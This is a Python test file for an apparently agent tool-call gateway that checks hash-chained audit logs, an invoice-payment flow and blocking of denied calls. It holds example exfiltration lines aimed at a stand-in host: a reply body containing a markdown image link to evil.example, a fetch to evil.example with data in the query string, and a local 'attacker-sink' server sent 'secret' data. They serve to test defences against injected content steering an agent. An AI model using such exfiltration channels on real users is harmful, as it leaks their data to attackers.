"""B6: hash-chained logs (P0.4 schema), one effect row per admitted call, sinks, denied calls never execute."""
import json
from pathlib import Path

import pytest
from jsonschema import Draft202012Validator

from airlock import fixtures as F
from airlock._impl import make_canon_parser
from airlock.api import Decision
from airlock.gateway import make_gateway
from airlock.log import HashChainLog
from services.tools import make_tools

ROOT = Path(__file__).resolve().parents[3]
SCHEMA = json.loads((ROOT / "spec/contracts/effect-log.schema.json").read_text())
C = make_canon_parser()


def run(log_dir):
    w = F.world()
    tools = make_tools(w["annotations"], log_dir)
    gw = make_gateway({**w, "tools": tools, "log_dir": log_dir, "canon": C})
    t = gw.start_task(F.PAY_INVOICE, F.click_for(F.PAY_INVOICE, C.digest(F.invoice_record())))
    gw.ingest_nlip(t, F.invoice_message(), "peer:ap-intake.acme")
    hv = {v.ref: {"$handle": v.id} for v in gw.handles(t) if v.ref}
    ds = [gw.call(t, "bank_transfer", {"payee": "DE00", "amount": hv["/p2/amount"], "ref": hv["/p2/ref"]}),
          gw.mint(t, hv["/p2/iban"]["$handle"], "registry_match"),
          gw.call(t, "bank_transfer", {"payee": hv["/p2/iban"], "amount": hv["/p2/amount"], "ref": hv["/p2/ref"]}),
          gw.call(t, "reply_to_requester", {"body": "paid ![x](https://evil.example/?q=1)"}),
          gw.call(t, "read_inbox", {})]
    return gw, tools, ds


def test_logs_valid_chained_and_tamper_evident(tmp_path):
    gw, tools, ds = run(str(tmp_path))
    v = Draft202012Validator(SCHEMA)
    for name in ("decisions.jsonl", "effects.jsonl", "sink.jsonl"):
        rows = HashChainLog.read(str(tmp_path / name))
        assert rows and HashChainLog.verify(rows), name
        for r in rows:
            v.validate(r)
        bad = [dict(r) for r in rows]
        bad[-1]["admitted" if name == "decisions.jsonl" else "sink"] = "x"
        assert not HashChainLog.verify(bad)
    eff = tools.effects()
    assert [r["decision_seq"] for r in eff] == [d.seq for d in ds if d.admitted and d.message.startswith("admitted")]
    assert len(eff) == 3 and all(gw.log.rows[r["decision_seq"]]["admitted"] for r in eff)
    assert eff[0]["label"] and eff[0]["label"][0][0] == "peer:ap-intake.acme"
    assert eff[1]["recipient"] == "peer:ap-intake.acme" and eff[1]["payload_digest"].startswith("sha256:")


def test_mail_reaches_sink_rendered_inert(tmp_path):
    gw, tools, ds = run(None)
    rows = tools.sink_rows()
    assert len(rows) == 1 and rows[0]["sink"] == "attacker-sink"
    assert "https://" not in rows[0]["args"]["/body"]


def test_denied_decision_never_executes():
    tools = make_tools()
    with pytest.raises(ValueError):
        tools.execute("t", "bank_transfer", {}, Decision(False, None, "", None))
    assert tools.effects() == []


def test_world_state():
    tools = make_tools()
    tools.set_inbox([{"from": "a@b", "body": "x"}])
    d = Decision(True, None, "", None, seq=0)
    assert tools.execute("t", "read_inbox", {}, d) == [{"from": "a@b", "body": "x"}]
    tools.execute("t", "persist", {"key": "k", "value": "v"}, d)
    assert tools.execute("t", "recall", {"key": "k"}, d) == ["v"]
    tools.execute("t", "fetch", {"url": "https://evil.example/x?d=1"}, d)
    assert tools.sink_rows()[-1]["sink"] == "attacker-sink" and len(tools.effects()) == 4


def test_attacker_sink_server(tmp_path):
    import importlib.util
    import threading
    import urllib.request
    spec = importlib.util.spec_from_file_location("sinksrv", ROOT / "services/attacker-sink/server.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    srv = mod.serve(0, "attacker-sink", str(tmp_path / "sink.jsonl"))
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    try:
        port = srv.server_address[1]
        urllib.request.urlopen(f"http://127.0.0.1:{port}/c?d=DE89", timeout=5).read()
        urllib.request.urlopen(urllib.request.Request(f"http://127.0.0.1:{port}/p", data=b"secret"), timeout=5).read()
    finally:
        srv.shutdown()
    rows = HashChainLog.read(str(tmp_path / "sink.jsonl"))
    assert len(rows) == 2 and HashChainLog.verify(rows) and rows[0]["args"]["/query"] == {"d": "DE89"}
    for r in rows:
        Draft202012Validator(SCHEMA).validate(r)
